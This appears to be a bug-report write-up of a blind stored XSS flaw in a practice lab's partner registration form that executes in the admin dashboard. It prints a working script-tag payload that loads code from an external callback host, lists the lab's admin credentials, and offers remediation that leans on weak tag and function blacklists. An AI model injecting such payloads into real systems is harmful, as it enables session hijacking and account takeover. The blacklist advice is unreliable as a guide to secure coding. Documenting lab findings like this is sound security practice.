## Title
Blind Stored XSS - Informatica
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://partners.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A Blind Stored Cross-Site Scripting (XSS) vulnerability was identified in the partner registration functionality of the Informatica Cloud application. The Full Name and Company Name fields accept HTML/script content, which is stored and later displayed in the admin dashboard without proper output encoding.

A JavaScript payload using an external xss.report callback was submitted during registration. After the account was created and the stored data was viewed in the admin dashboard, a callback was recorded on the XSS reporting service. This demonstrates stored script execution in a separate administrative browsing context.

## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1.Open the partner registration page: https://partners.pwnedbox.site/?view=register
2.Enter the following XSS payload in the Full Name field: "><script src=https://xss.report/c/priyanshxop></script>
3.Enter the payload in the Company Name field as shown in the screenshots.
4.Complete the required Email Address and Password fields.
5.Click Create Account to submit the registration form.
6.Verify that the application displays the account creation and registration success messages.
7.Access the Admin Portal and log in using the credentials shown in the lab:
username  admin
pass admin123
8.Navigate to the registered users section and locate the newly created account.
9.Observe that the submitted payload is stored and displayed in the user's Name and Company fields.
10.Check the XSS reporting dashboard at https://xss.report/ and verify that a callback associated with the affected partner page has been recorded.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
Image 1: create ypur account 

<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/d0d2da02-a558-4141-ad11-e37218745460" />

Image 2: Admin login page showing the lab-provided administrator credentials.

<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/9e035cd0-2db4-49de-9d31-461b911cf09e" />

Image 3: Admin dashboard displaying the stored payload in the registered user's record.

<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/381eb211-5142-4eb5-888e-404a63367e22" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
1.It allows attackers to hijack user session

2.It potentially leads to full account takeover

3.It allows to perform unauthorized actions within the vulnerable application



## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
.Filter out HTML tags like: <script>, <img>, <svg> from the Report Name field before saving anything to the database

2.Filter out JavaScript methods like: alert(), confirm(), prompt() so even if a tag slips through the method won't execute

3.If you're using PHP then use htmlspecialchars() function before rendering any user input back to the page

4.Use Cloudflare as they have so many WAF rules that almost all XSS payloads will be blocked automatically before even reaching the server
